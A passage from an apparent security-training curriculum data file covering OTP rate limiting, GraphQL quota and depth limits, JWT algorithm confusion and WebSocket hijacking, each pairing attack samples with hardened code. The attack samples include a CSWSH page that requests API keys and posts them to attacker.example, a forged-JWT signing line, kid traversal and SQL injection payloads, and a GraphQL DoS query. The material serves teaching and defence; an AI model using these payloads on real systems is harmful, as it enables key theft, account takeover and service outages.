          "Per-IP rate limiting fails against distributed proxy pools and lets attackers burn SMS budget or brute-force OTPs.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "otp-hardened.ts",
        code: `import express from "express";
const app = express();

app.post("/api/auth/send-otp", async (req, res) => {
  const { phone, challengeToken, idempotencyKey } = req.body ?? {};
  if (
    typeof phone !== "string" ||
    typeof challengeToken !== "string" ||
    typeof idempotencyKey !== "string" ||
    idempotencyKey.length < 16
  ) {
    return res.status(400).json({ error: "Invalid OTP request payload" });
  }
  const normalizedPhone = normalizeE164(phone);

  // 1. Verify single-use proof-of-human token server-side
  const challengeOk = await verifyTurnstileOnce(challengeToken, req.ip);
  if (!challengeOk) {
    return res.status(403).json({ error: "Human verification failed" });
  }

  // 2. Multi-dimensional sliding-window quotas (phone, /24 IPv4 or /64 IPv6 prefix, edge-set JA4)
  const phoneAllowed = await redisLimiter.consume(\`otp:phone:\${normalizedPhone}\`, 3, 900);
  const subnetAllowed = await redisLimiter.consume(\`otp:subnet:\${networkPrefix(req.ip)}\`, 20, 900);
  const ja4Allowed = await redisLimiter.consume(\`otp:ja4:\${req.headers["x-ja4"] ?? "none"}\`, 15, 900);

  if (!phoneAllowed || !subnetAllowed || !ja4Allowed) {
    return res.status(429).json({ error: "Too many verification requests" });
  }

  // 3. Enforce single-use idempotency to stop concurrent bursts
  const locked = await redis.set(\`otp:lock:\${idempotencyKey}\`, "1", "EX", 60, "NX");
  if (!locked) return res.status(409).json({ error: "Duplicate request" });

  await smsProvider.sendOtp(normalizedPhone);
  res.json({ sent: true });
});`,
        annotation:
          "Validates required inputs and idempotencyKey length, enforces single-use human verification, normalizes E.164 numbers, applies IPv4/IPv6-aware multi-dimensional Redis quotas, and deduplicates bursts atomically.",
      },
      walkthrough: [
        "Validate `phone`, `challengeToken`, and `idempotencyKey` first so an omitted `idempotencyKey` cannot acquire a shared `otp:lock:undefined` key and block other users.",
        "Normalize the phone number to canonical E.164 format so `+15550199` and `+1 (555) 0199` map to the exact same rate-limit bucket.",
        "Verify the proof-of-human token server-side with the provider API and burn it immediately to prevent replay.",
        "Evaluate independent quotas across normalized phone, IPv4 `/24` or IPv6 `/64` prefix, and edge-injected `x-ja4` (stripped from untrusted client headers at the proxy) before triggering paid SMS delivery.",
      ],
    },
    caveats: [
      {
        title: "Non-Canonical Inputs Split Rate-Limit Buckets",
        detail:
          "Attacking 'User@Example.com' vs 'user+1@example.com' or '+1-555-1234' vs '+15551234' bypasses per-identifier limits if canonicalization occurs after rate limiting.",
      },
      {
        title: "IP Headers Can Be Spoofed If Misconfigured",
        detail:
          "Reading X-Forwarded-For directly without stripping untrusted client headers lets bots bypass IP rate limits by adding 'X-Forwarded-For: 1.2.3.4' on each request.",
      },
      {
        title: "Shared NATs, Corporate VPNs & Accessibility False Positives",
        detail:
          "Aggressive subnet blocks and visual CAPTCHAs lock out carrier CGNAT users, campus networks, and assistive-technology users; apply risk-tiered step-up challenges (non-interactive Turnstile or passkeys) before hard blocks.",
      },
    ],
    edgeCases: [
      {
        title: "CAPTCHA Token Replay Across Endpoints",
        scenario:
          "A bot solves one Turnstile challenge on `/signup` and replays the same token 50 times against `/send-otp` because the backend validates token signature without checking `action` or burning the token.",
        mitigation:
          "Verify the expected `action` and `hostname` fields in challenge verification responses and enforce single-use token tracking in Redis.",
      },
      {
        title: "GraphQL Batching / Aliasing Multiplying Requests",
        scenario:
          "A single HTTP POST to `/graphql` contains 100 `login` or `redeemCoupon` mutations aliased as `a1: login(...) a2: login(...)`, bypassing an HTTP-request-per-minute rate limiter.",
        mitigation:
          "Rate limit inside the business resolver per mutation invocation and cap GraphQL query aliases/batch array size at the gateway.",
      },
      {
        title: "SMS Toll-Fraud Pumping Across Sequential Prefix Ranges",
        scenario:
          "Bots send one OTP request each to thousands of sequential numbers in a high-cost country dialing prefix, bypassing per-phone-number rate limits while draining SMS budgets.",
        mitigation:
          "Enforce per-country/prefix velocity caps, require a verified proof-of-human token before SMS dispatch, and block unapproved dialing prefixes at the SMS gateway.",
      },
    ],
    detection: [
      {
        source: "API gateway / bot-management telemetry",
        signal:
          "Spikes in proof-of-human verification failures, automated JA4 TLS fingerprints, or distributed residential-ASN bursts hitting `/send-otp`, `/signup`, or `/checkout`.",
      },
      {
        source: "Application & Redis limiter metrics",
        signal:
          "Elevated HTTP 429 rates on sensitive business flows or OTP verification-to-send conversion dropping below 15% (strong indicator of SMS pumping).",
      },
      {
        source: "SMS provider & billing alerts",
        signal:
          "Real-time spend or outbound message volume anomaly by country dialing prefix exceeding rolling 7-day baselines.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Implement a multi-dimensional Redis sliding-window limiter and stateful workflow token for a local Docker checkout/OTP demo app, then test against IP-header spoofing and GraphQL alias batching.",
      tools: ["Redis", "Burp Intruder", "k6", "Cloudflare Turnstile"],
      verificationSteps: [
        "Send requests rotating `X-Forwarded-For` values and verify the limiter uses the trusted edge client IP and account identifier.",
        "Attempt to replay a verified challenge token twice and confirm the second request fails with HTTP 403.",
        "Submit non-canonical email/phone variations (`+1 (555)...`) and confirm they hit the same normalized quota bucket.",
        "Send requests with an omitted `idempotencyKey` and sequential numbers in one prefix against a local mock-SMS sink, verifying HTTP 400/429 rejection before any SMS is queued.",
      ],
    },
    relatedIds: [23, 27, 48, 63],
  },
  {
    id: 27,
    slug: "27-api-quota-graphql-depth-schema-validation",
    stageId: 1,
    title: "API Quota Enforcement, GraphQL Depth Limits & Schema Validation",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Preventing denial-of-service and \"denial of wallet\" (API4) plus unsafe third-party consumption (API10) using per-user rate limits, pagination caps, GraphQL query depth bounds, and OpenAPI/JSON schema checks.",
    mentalModel:
      "API endpoints convert single HTTP requests into expensive CPU, memory, database joins, or metered third-party/LLM billing charges. Without strict resource ceilings (API4 Unrestricted Resource Consumption), attackers trigger application DoS or 'denial of wallet' using unbounded pagination (`?limit=9999999`), deeply nested GraphQL queries, or huge file/regex inputs. Meanwhile, API10 (Unsafe Consumption of APIs) reminds defenders that data returned by third-party webhooks or partner APIs is also untrusted input that must pass strict schema validation before entering internal sinks.",
    standards: [
      "OWASP API Security Top 10 API4:2023 Unrestricted Resource Consumption",
      "OWASP API Security Top 10 API10:2023 Unsafe Consumption of APIs",
      "OWASP ASVS 5.0 V4 API and Web Service",
      "CWE-770 Allocation of Resources Without Limits or Throttling",
    ],
    subtopics: [
      {
        title: "Pagination Bounds & Response Size Caps",
        explanation:
          "Accepting arbitrary `limit`, `pageSize`, or `export` ranges lets one query dump millions of rows, exhausting ORM memory and database I/O. Enforce small upper bounds (e.g., max 100), prefer cursor-based pagination over deep OFFSET scans, and enforce request body size limits at the edge.",
        keyMechanism:
          "Clamp pagination limits server-side (Math.min(limit, 100)) and reject oversized payloads before JSON parsing.",
      },
      {
        title: "GraphQL Depth, Complexity & Alias Bounds",
        explanation:
          "GraphQL schemas with circular relationships (`user { friends { friends { ... } } }`) allow exponential query expansion inside a single HTTP POST. Defense requires maximum query depth, static cost/complexity analysis (scoring list multipliers), alias caps, and disabling introspection in production.",
        keyMechanism:
          "Enforce validation rules (depth limit <= 6, query complexity budget, alias limit <= 10) and persisted queries (APQ allowlists) before execution.",
      },
      {
        title: "Token-Bucket Quotas & Denial-of-Wallet Protection",
        explanation:
          "When endpoints invoke paid downstream APIs (SMS, KYC, LLM inference, PDF rendering), rate limits must be expressed in compute/cost units per tenant per day rather than raw HTTP request counts alone.",
        keyMechanism:
          "Enforce per-tenant cost quotas and billing circuit breakers at the API gateway.",
      },
      {
        title: "Strict OpenAPI / JSON Schema Validation (Inbound & API10 Outbound)",
        explanation:
          "Validating both incoming client requests and incoming responses from third-party APIs/webhooks against strict schemas (additionalProperties: false, bounded string lengths, ReDoS-safe regexes, explicit formats) blocks mass assignment, type confusion, and downstream injection.",
        keyMechanism:
          "Validate both client payloads and third-party API responses through strict JSON Schema / OpenAPI / Zod contracts.",
      },
    ],
    practicalExample: {
      title: "GraphQL Complexity/Depth Limiting and Third-Party Webhook Schema Validation",
      scenario:
        "A GraphQL gateway allows exponential nested queries and a billing service ingests third-party webhook payloads without schema checks.",
      vulnerableOrAttack: {
        language: "graphql",
        filename: "dos-query.graphql",
        code: `# Attack 1: Exponential circular query + alias amplification (API4)
query ExploitDoS {
  a1: user(id: "1") { friends(first: 100) { friends(first: 100) { friends(first: 100) { id email } } } }
  a2: user(id: "1") { friends(first: 100) { friends(first: 100) { friends(first: 100) { id email } } } }
  # ... repeated 50 times in one HTTP POST
}`,
        annotation:
          "A single HTTP request triggers millions of nested resolver calls, bypassing HTTP-level RPS rate limits.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "graphql-and-api10-hardened.ts",
        code: `import depthLimit from "graphql-depth-limit";
import { createComplexityLimitRule } from "graphql-validation-complexity";
import { z } from "zod";

// 1. GraphQL validation rules executed prior to resolver execution
export const graphqlValidationRules = [
  depthLimit(5),
  createComplexityLimitRule(1000, {
    scalarCost: 1,
    objectCost: 5,
    listFactor: 10,
  }),
];

// 2. API10: Strictly validate third-party API/webhook responses before trusting data
const PartnerWebhookSchema = z
  .object({
    eventId: z.string().uuid(),
    status: z.enum(["paid", "failed"]),
    amountCents: z.number().int().positive().max(10_000_000),
    redirectUrl: z
      .string()
      .url()
      .refine(
        (u) => {
          const parsed = new URL(u);
          return parsed.protocol === "https:" && parsed.hostname === "checkout.partner.example";
        },
        { message: "Untrusted redirect destination" }
      ),
  })
  .strict();

export function parsePartnerWebhook(rawThirdPartyJson: unknown) {
  return PartnerWebhookSchema.parse(rawThirdPartyJson);
}`,
        annotation:
          "Caps GraphQL nesting depth and weighted resolver complexity pre-execution, and enforces strict schema and destination-host contracts on third-party data (API10).",
      },
      walkthrough: [
        "In `dos-query.graphql`, nesting `friends(first: 100)` four levels deep and repeating via aliases explodes database and resolver load under one HTTP request.",
        "Adding `depthLimit(5)` and `createComplexityLimitRule(1000)` computes the static query AST cost before any resolver executes and rejects over-budget queries immediately.",
        "For third-party integrations (API10), `PartnerWebhookSchema` blocks unexpected fields, negative amounts, `javascript:` URIs, and untrusted redirect hosts from entering internal logic.",
        "Pair pre-execution validation rules with disabled HTTP query batching (or per-batch cost budgets) and persisted query allowlists, then confirm deep queries and malformed webhooks fail before touching database resolvers.",
      ],
    },
    caveats: [
      {
        title: "Depth Limits Alone Do Not Stop Alias or Batch DoS",
        detail:
          "A flat query at depth 2 with 500 aliased fields (`a1: expensiveSearch ... a500: expensiveSearch`) passes a depth limit of 5 cleanly; you must also enforce complexity/cost and alias limits.",
      },
      {
        title: "OpenAPI Schema Regexes Can Introduce ReDoS",
        detail:
          "Validating input with catastrophic-backtracking regex patterns (e.g., `(a+)+$`) turns the schema validator itself into a CPU DoS target; use RE2 or linear-time validators.",
      },
      {
        title: "GraphQL HTTP Batching Multiplies Single-Document Limits",
        detail:
          "Endpoints accepting JSON arrays of GraphQL operations (`[{ \"query\": \"...\" }, ...]`) run depth and complexity checks per item; disable query batching in production or enforce an aggregate complexity ceiling across the entire batch.",
      },
    ],
    edgeCases: [
      {
        title: "GraphQL Field Duplication & Circular Fragments",
        scenario:
          "An attacker hides massive field duplication inside named GraphQL fragments (`fragment F on User { ... }`) or forces parser CPU exhaustion via deeply nested selection sets before validation runs.",
        mitigation:
          "Enforce maximum raw query byte size, max parser token count, and disable arbitrary dynamic queries in favor of Persisted Queries in production.",
      },
      {
        title: "Unsafe Third-Party Redirect / Content Ingestion (API10)",
        scenario:
          "A backend fetches user avatar metadata from an external OAuth provider or shipping API and inserts the returned string directly into SQL or HTML without validation.",
        mitigation:
          "Treat all third-party API responses identically to untrusted browser input: validate types, lengths, and URL schemes before storage or rendering.",
      },
      {
        title: "Deep OFFSET Scans & Argument-Blind Complexity Scoring",
        scenario:
          "An API caps `limit` at 100 yet accepts `?offset=5000000`, forcing full-table scans, or runs static GraphQL complexity scoring that ignores `friends(first: 999999)` list multipliers.",
        mitigation:
          "Use cursor (keyset) pagination instead of high offsets, clamp `first`/`limit` strictly (`1..100`) at validation time, and configure complexity rules to multiply node cost by the parsed list argument.",
      },
    ],
    detection: [
      {
        source: "API gateway / GraphQL engine logs",
        signal:
          "Spikes in rejected operations hitting depth, alias, complexity, or payload-size ceilings, or production clients probing `__schema`/`__type` introspection and HTTP batch arrays.",
      },
      {
        source: "APM & database slow-query telemetry",
        signal:
          "Sudden p99 latency spikes, connection-pool exhaustion, or queries with large `OFFSET` scans and deep nested joins correlated to a single API key or tenant.",
      },
      {
        source: "Webhook ingestion & billing alerts",
        signal:
          "API10 third-party schema validation rejections and per-tenant compute/downstream spend anomalies exceeding daily budget caps.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Stand up a local Apollo/Yoga GraphQL server in Docker, test depth/alias/batch DoS with InQL or BatchQL, then add depth limits, complexity scoring, and persisted query allowlists.",
      tools: ["Burp InQL", "GraphQL Voyager", "k6", "Zod / AJV"],
      verificationSteps: [
        "Submit a depth-8 circular query and verify the GraphQL validation layer rejects it before calling any database resolver.",
        "Send a flat query with 100 aliases and verify complexity budgeting blocks execution.",
        "Feed malformed third-party JSON (negative numbers, extra keys, `javascript:` or untrusted redirect host) to the API10 schema parser and verify rejection.",
        "Send a batched JSON array of 20 operations and a `friends(first: 10000)` query to the local server, confirming batch limits and argument caps reject both pre-execution.",
      ],
    },
    relatedIds: [5, 25, 26, 117],
  },
  {
    id: 28,
    slug: "28-jwt-exploitation-hardening",
    stageId: 1,
    title: "JWT Exploitation & Hardening (Algorithm Confusion & Lifetimes)",
    type: "Both",
    difficulty: "Intermediate",
    summary:
      "Testing JSON Web Tokens for algorithm confusion and weak secrets, while enforcing short token lifetimes, strict signature validation, and explicit algorithm pinning.",
    mentalModel:
      "A JSON Web Token (JWT) embeds self-asserted claims signed by an issuer, shifting session verification from a database lookup to cryptographic verification. Because the JWT header is untrusted attacker-controlled input read before the signature is verified, libraries that dynamically obey the header's 'alg', 'kid', 'jku', or 'x5u' parameters allow attackers to dictate how the server verifies the token itself. Hardening requires ignoring header-driven verification choices: pin the exact allowed algorithm server-side, validate 'iss' and 'aud', enforce short expiration windows, and sanitize or avoid dynamic key lookups.",
    standards: [
      "OWASP Top 10:2025 A07 Authentication Failures",
      "OWASP ASVS 5.0 V9 Self-Contained Tokens",
      "RFC 8725 JSON Web Token Best Current Practices",
      "CWE-347 Improper Verification of Cryptographic Signature",
    ],
    subtopics: [
      {
        title: "Algorithm None & RS256-to-HS256 Confusion",
        explanation:
          "Legacy verifiers accepted 'alg: none' with an empty signature, or used a single `verify(token, key)` parameter where switching header `'alg'` from RS256 (asymmetric) to HS256 (symmetric) made the server verify an HMAC signature using its publicly known RSA public key as the HMAC secret.",
        keyMechanism:
          "Pin an explicit single-family allowlist (`algorithms: ['RS256']` or `'EdDSA'`) in verifier options and separate asymmetric/symmetric keys.",
      },
      {
        title: "Header Parameter Injection: kid, jku, and x5u",
        explanation:
          "The 'kid' (Key ID) header tells the server which key to fetch. Unsanitized 'kid' values lead to SQL injection (`' UNION SELECT 'known_secret'--`) or path traversal (`../../../../dev/null`, signing with an empty string). Similarly, trusting 'jku' or 'x5u' URLs forces SSRF to fetch an attacker's JWKS.",
        keyMechanism:
          "Restrict 'kid' to an explicit alphanumeric key map / static JWKS endpoint and reject 'jku', 'x5u', and embedded 'jwk' headers.",
      },
      {
        title: "Weak HMAC Secrets & Claim Validation Gaps",
        explanation:
          "HS256 tokens signed with dictionary words or default secrets can be cracked offline via hashcat in seconds. Additionally, omitting 'aud' (audience) and 'iss' (issuer) validation allows cross-service token replay (confused deputy across microservices).",
        keyMechanism:
          "Prefer asymmetric EdDSA/ES256 (or 256-bit+ high-entropy HS256 secrets) and enforce strict iss, aud, exp, and nbf checks.",
      },
      {
        title: "Short Lifetimes, Refresh Rotation & Revocation",
        explanation:
          "Stateless JWTs remain valid until 'exp' even after logout or password change unless checked against a revocation store. Keep access token TTLs short (5-15 minutes), rotate refresh tokens with reuse detection, and maintain a Redis JTI denylist for high-risk revocations.",
        keyMechanism:
          "Pair 5-15 minute access JWTs with stateful opaque refresh tokens stored in HttpOnly, Secure, SameSite cookies.",
      },
    ],
    practicalExample: {
      title: "RS256-to-HS256 Algorithm Confusion vs. Pinned JOSE Verification",
      scenario:
        "An API reads the JWT header dynamically with a permissive library call, letting an attacker sign forged admin tokens using the public key under HS256.",
      vulnerableOrAttack: {
        language: "javascript",
        filename: "jwt-vulnerable.js",
        code: `import jwt from "jsonwebtoken";
import fs from "node:fs";

const PUBLIC_KEY = fs.readFileSync("./keys/public.pem", "utf8");

export function verifyVulnerable(token) {
  // Vulnerable: missing 'algorithms' option in older versions / permissive wrappers
  // allows attacker to set header {"alg":"HS256"} and sign HMAC using PUBLIC_KEY bytes
  return jwt.verify(token, PUBLIC_KEY);
}

// Attacker forge script:
// const forged = jwt.sign({ sub: "1", role: "admin" }, PUBLIC_KEY, { algorithm: "HS256" });`,
        annotation:
          "Failing to pin the expected asymmetric algorithm lets an attacker convert an RS256 verifier into an HS256 verifier keyed with the public PEM.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "jwt-hardened.ts",
        code: `import { jwtVerify, importSPKI } from "jose";
import fs from "node:fs";

const PUBLIC_PEM = fs.readFileSync("./keys/public.pem", "utf8");
const PUBLIC_KEY_PROMISE = importSPKI(PUBLIC_PEM, "ES256");

export async function verifyHardened(token: string) {
  const key = await PUBLIC_KEY_PROMISE;
  const { payload } = await jwtVerify(token, key, {
    algorithms: ["ES256"], // Strict explicit algorithm pinning
    issuer: "https://auth.example.com",
    audience: "api.example.com",
    maxTokenAge: "15m",
    clockTolerance: 5,
    requiredClaims: ["sub", "exp", "iat", "jti"],
  });

  if (await isRevokedJti(String(payload.jti))) {
    throw new Error("Token revoked");
  }
  return payload;
}`,
        annotation:
          "Uses modern jose with importSPKI, pins ES256 exclusively, bounds token age to 15 minutes, validates issuer/audience/requiredClaims, and checks JTI revocation.",
      },
      walkthrough: [
        "In `jwt-vulnerable.js`, an attacker fetches the public key from `/.well-known/jwks.json`, sets `alg: HS256`, and computes an HMAC-SHA256 using the public PEM bytes (mitigated in newer `jsonwebtoken` v9 unless asymmetric checks are overridden).",
        "In `jwt-hardened.ts`, `importSPKI` binds the key explicitly to `ES256` and `jwtVerify` rejects any token whose header `alg` is not `ES256`.",
        "Strict `issuer`, `audience`, `maxTokenAge: '15m'`, short `clockTolerance`, `requiredClaims`, and `jti` revocation checks close cross-service replay, overly long token lifetimes, and post-logout reuse.",
        "Verify by submitting tokens with `alg: none`, `alg: HS256`, wrong `aud`, age >15 minutes, and revoked `jti` values against a local verifier and confirming every case throws before reaching route handlers.",
      ],
    },
    caveats: [
      {
        title: "Storing JWTs in localStorage Exposes Them to XSS",
        detail:
          "Any XSS flaw immediately exfiltrates tokens stored in localStorage or sessionStorage; prefer HttpOnly, Secure, SameSite cookies or BFF (Backend-for-Frontend) session proxies.",
      },
      {
        title: "Unencrypted JWT Claims Are Publicly Readable",
        detail:
          "Standard JWS tokens are only Base64URL-encoded, not encrypted; never put PII, internal secrets, or database passwords inside JWT claims.",
      },
      {
        title: "Key Rotation Overlap Window Must Respect Max TTL",
        detail:
          "Dropping an old public key from JWKS immediately upon rotation invalidates active sessions; retain retiring verification keys for at least one maximum access-token lifetime.",
      },
    ],
    edgeCases: [
      {
        title: "JWT kid SQL Injection and Path Traversal",
        scenario:
          "A verifier resolves `kid` by reading `/app/keys/${header.kid}` or querying `SELECT key FROM signing_keys WHERE id = '${header.kid}'`. Sending `kid: '../../../../dev/null'` (empty secret) or SQL `UNION SELECT '123'` lets the attacker pick the signing secret.",
        mitigation:
          "Never use `kid` in SQL concatenation or file paths; look up `kid` strictly in an in-memory `Map` of preloaded JWKS keys matching `^[a-zA-Z0-9_-]{1,64}$`.",
      },
      {
        title: "Embedded JWK & JKU SSRF Spoofing",
        scenario:
          "An endpoint trusts the self-signed `jwk` embedded inside the JWT header or fetches `jku: https://attacker.example/jwks.json` directly.",
        mitigation:
          "Ignore embedded `jwk`, `jku`, and `x5u` headers entirely; load verification keys exclusively from a statically configured trusted JWKS URL or local key store.",
      },
      {
        title: "Cross-Service Token Substitution & Missing `typ` Validation",
        scenario:
          "An identity provider signs OIDC ID Tokens (`typ: JWT`) and OAuth Access Tokens (`typ: at+jwt`) with the same JWKS key; an API that omits `aud` or `typ` checks accepts an ID Token or a token issued for another service.",
        mitigation:
          "Enforce exact `aud`, `iss`, and `typ` header validation per RFC 8725 and RFC 9068, or segregate signing keys by token purpose.",
      },
    ],
    detection: [
      {
        source: "API gateway / auth middleware logs",
        signal:
          "Spikes in JWT verification errors categorized by reason (`alg` mismatch, invalid `iss`/`aud`, unknown `kid`, `maxTokenAge`/`exp` exceeded, or revoked `jti` replay) per IP or subject.",
      },
      {
        source: "WAF / request inspection telemetry",
        signal:
          "Decoded bearer headers containing `alg: none`, untrusted `jku`/`x5u`/`jwk` fields, or path-traversal and SQL characters inside `kid`.",
      },
      {
        source: "IdP & JWKS audit logs",
        signal:
          "Tokens minted with `exp - iat` exceeding policy (>15 minutes for access tokens), unexpected JWKS key additions, or refresh-token reuse triggering session-family revocation.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger JWT Attacks labs (alg=none, weak secret brute-force, kid path traversal, jwk/jku injection, and RS256-to-HS256 confusion), then test a local `jose` verifier.",
      tools: ["Burp JWT Editor", "jwt_tool", "hashcat", "jose"],
      verificationSteps: [
        "Use `jwt_tool` or JWT Editor to test `alg=none`, HS256 public-key confusion, and `kid` traversal (`../../../dev/null`) against a local test endpoint.",
        "Run `hashcat -m 16500` against a weak HS256 sample token in your lab to observe dictionary-secret cracking speed.",
        "Confirm the hardened `jose` verifier rejects all manipulated headers and honors `jti` revocation.",
        "Replay an expired JWT, a token older than 15 minutes (`iat`), and a valid token minted for a different `aud`, verifying HTTP 401 on each.",
      ],
    },
    relatedIds: [24, 64, 65, 92, 94],
  },
  {
    id: 29,
    slug: "29-websocket-security-cswsh-testing",
    stageId: 1,
    title: "WebSocket Security & CSWSH Testing",
    type: "Both",
    difficulty: "Intermediate",
    summary:
      "Detecting Cross-Site WebSocket Hijacking and missing message authorization on persistent bidirectional channels, and enforcing origin checks plus per-message authentication.",
    mentalModel:
      "WebSockets begin with an HTTP/1.1 Upgrade handshake and transition into a long-lived, full-duplex TCP tunnel. Because browsers automatically attach ambient cookies to the Upgrade handshake regardless of which website initiated `new WebSocket('wss://...')` (and browsers do NOT enforce CORS preflights on WebSocket connections), any server relying on cookies without strict Origin validation is vulnerable to Cross-Site WebSocket Hijacking (CSWSH, effectively CSRF over a bidirectional socket). Furthermore, because HTTP routing middleware runs only once during the handshake, every subsequent frame must re-verify authorization and sanitize inputs independently.",
    standards: [
      "OWASP Top 10:2025 A01 Broken Access Control",
      "OWASP ASVS 5.0 V4.4 WebSockets",
      "RFC 6455 The WebSocket Protocol",
      "CWE-352 Cross-Site Request Forgery",
    ],
    subtopics: [
      {
        title: "Cross-Site WebSocket Hijacking (CSWSH)",
        explanation:
          "When a malicious third-party page executes `const ws = new WebSocket('wss://victim.example/chat')`, the browser sends the victim's session cookies automatically. Without server-side Origin checks or handshake CSRF tokens, the attacker reads private messages and dispatches authenticated commands.",
        keyMechanism:
          "Validate the Origin header strictly against an exact-match origin allowlist on every WebSocket upgrade request and bind a short-lived CSRF/ticket token.",
      },
      {
        title: "Per-Message Authentication, Expiry & BOLA",
        explanation:
          "WebSocket connections stay open for hours, outliving revoked JWTs or downgraded user permissions. Servers must verify per-frame authorization (e.g., whether user A is still permitted to subscribe to room B) and terminate sockets upon token expiration or logout.",
        keyMechanism:
          "Check object-level authorization and session validity on every inbound message rather than trusting handshake state forever.",
      },
      {
        title: "WebSocket Input Injection (XSS, SQLi & Prototype Pollution)",
        explanation:
          "Automated HTTP scanners often test only the Upgrade request and ignore binary/JSON WebSocket frames. Attackers inject SQLi, stored XSS, or prototype pollution payloads inside messages (e.g., `{\"action\":\"search\",\"q\":\"' OR 1=1--\"}`).",
        keyMechanism:
          "Parse and validate every WebSocket message against strict schemas and apply parameterized queries / output encoding downstream.",
      },
      {
        title: "wss:// Transport, Frame Size & Rate Limits",
        explanation:
          "Plaintext `ws://` traffic exposes tokens and messages to MITM tampering, while unbounded `maxPayload` settings allow memory-exhaustion DoS via huge frames or frame floods.",
        keyMechanism:
          "Mandate `wss://` (TLS), set `maxPayload` bounds (e.g., 64 KB), and enforce per-connection message rate limits.",
      },
    ],
    practicalExample: {
      title: "CSWSH Exploit Page vs. Strict Origin + Ticket-Auth WebSocket Upgrade",
      scenario:
        "A trading dashboard opens a WebSocket using cookie authentication without verifying Origin, allowing any malicious site visited by the user to stream orders and execute trades.",
      vulnerableOrAttack: {
        language: "html",
        filename: "cswsh-exploit.html",
        code: `<!DOCTYPE html>
<html>
<body>
<script>
  // Runs on https://attacker.example when an authenticated victim visits
  // Browser automatically attaches victim's session cookies to wss://app.example/ws
  const ws = new WebSocket("wss://app.example/ws");
  ws.onopen = () => {
    ws.send(JSON.stringify({ action: "export_api_keys" }));
  };
  ws.onmessage = (event) => {
    fetch("https://attacker.example/collect", {
      method: "POST",
      body: event.data,
      mode: "no-cors"
    });
  };
</script>
</body>
</html>`,
        annotation:
          "Demonstrates CSWSH: SameSite=None or Lax-bypassed cookie auth combined with missing Origin validation exposes full bidirectional control to third-party pages.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "ws-hardened.ts",
        code: `import { WebSocketServer } from "ws";
import type { IncomingMessage } from "node:http";

const ALLOWED_ORIGINS = new Set(["https://app.example.com"]);
const wss = new WebSocketServer({ noServer: true, maxPayload: 64 * 1024 });

export async function handleUpgrade(req: IncomingMessage, socket: any, head: Buffer) {
  const origin = req.headers.origin;
  // 1. Exact Origin allowlist check (rejects missing, null, and substring spoofs)
  if (!origin || !ALLOWED_ORIGINS.has(origin)) {
    socket.write("HTTP/1.1 403 Forbidden\\r\\n\\r\\n");
    socket.destroy();
    return;
  }

  // 2. Verify single-use opaque ticket issued via authenticated CSRF-protected POST
  const url = new URL(req.url ?? "/", "https://app.example.com");
  const ticket = url.searchParams.get("ticket");
  const session = ticket ? await consumeOneTimeWsTicket(ticket) : null;
  if (!session) {
    socket.write("HTTP/1.1 401 Unauthorized\\r\\n\\r\\n");
    socket.destroy();
    return;
  }

  wss.handleUpgrade(req, socket, head, (ws) => {
    ws.on("message", async (raw) => {
      try {
        // 3. Re-check session status and per-message schema/BOLA inside frame handler
        if (!(await isSessionActive(session.id))) return ws.close(4401, "Session expired");
        await dispatchValidatedMessage(session, raw.toString("utf8"));
      } catch {
        ws.close(1008, "Policy violation");
      }
    });
  });
}`,
        annotation:
          "Rejects invalid/null Origins before upgrading, requires a one-time CSRF-protected handshake ticket, caps maxPayload, re-validates session state per message, and fails closed with RFC 6455 code 1008 on errors.",
      },
      walkthrough: [
        "In `cswsh-exploit.html`, a third-party site opens `wss://app.example/ws`; the browser attaches cookies automatically without sending a CORS preflight.",
        "In `ws-hardened.ts`, `handleUpgrade` verifies `req.headers.origin` against an exact `Set` before switching protocols.",
        "The client must first acquire a single-use short-lived WebSocket ticket via an authenticated CSRF-protected `POST`, decoupling socket auth from ambient cookies.",
        "Inside the `message` listener, every frame re-checks `isSessionActive`, enforces schema and object authorization, and wraps async execution in `try/catch` to close invalid sessions fail-closed with RFC 6455 code `1008`.",
      ],
    },
    caveats: [
      {
        title: "SameSite=Lax Protects Most Cookies, Except Top-Level / Legacy Cases",
        detail:
          "Modern browsers treat SameSite=Lax cookies as withheld on cross-site WebSocket upgrades, yet cross-subdomain attacks, SameSite=None cookies, and older clients remain exposed without Origin + ticket validation.",
      },
      {
        title: "Passing Long-Lived JWTs in ?token= Query Strings",
        detail:
          "Query string tokens leak into proxy access logs, browser history, and APM traces; use short-lived single-use opaque tickets (5-second TTL) instead of long-lived JWTs.",
      },
      {
        title: "Sec-WebSocket-Protocol Token Smuggling & Zombie Connections",
        detail:
          "Stuffing bearer tokens into `Sec-WebSocket-Protocol` leaks credentials into reverse-proxy logs and breaks subprotocol negotiation; use single-use tickets and enforce server-side ping/pong idle timeouts so revoked sockets do not linger.",
      },
    ],
    edgeCases: [
      {
        title: "CSWSH Origin Regex Bypass & Null Origin",
        scenario:
          "A server checks `origin.includes('app.example.com')` or `/^https:\\/\\/.*app\\.example\\.com/` and allows `null` for local dev. Attackers bypass this via `https://app.example.com.attacker.example` or an `<iframe sandbox>` emitting `Origin: null`.",
        mitigation:
          "Use exact Set equality (`ALLOWED_ORIGINS.has(origin)`) rather than substring or unanchored regex checks, and never allow `null` in production.",
      },
      {
        title: "Cross-Message State Confusion & Channel Subscription BOLA",
        scenario:
          "A socket authenticates as User A, then sends `{\"type\":\"subscribe\",\"channel\":\"org-999-alerts\"}` without verifying User A belongs to org-999.",
        mitigation:
          "Enforce tenant/resource authorization on every subscribe, publish, and action frame.",
      },
      {
        title: "Sibling-Subdomain Cookie Scoping & Stripped Origin Headers",
        scenario:
          "Session cookies use `Domain=.example.com`, allowing a compromised sibling subdomain (`docs.example.com`) to open authenticated WebSockets when the allowlist trusts `*.example.com` or when a misconfigured proxy strips `Origin`.",
        mitigation:
          "Issue host-only session cookies (omit `Domain`), require exact-match Origin entries, and reject upgrades missing an `Origin` header on browser-facing endpoints.",
      },
    ],
    detection: [
      {
        source: "Reverse proxy / WebSocket gateway logs",
        signal:
          "HTTP 403 rejections on `Upgrade: websocket` handshakes caused by unexpected, missing, or `null` `Origin` headers, or repeated HTTP 401 failures from replayed handshake tickets.",
      },
      {
        source: "Application WebSocket telemetry",
        signal:
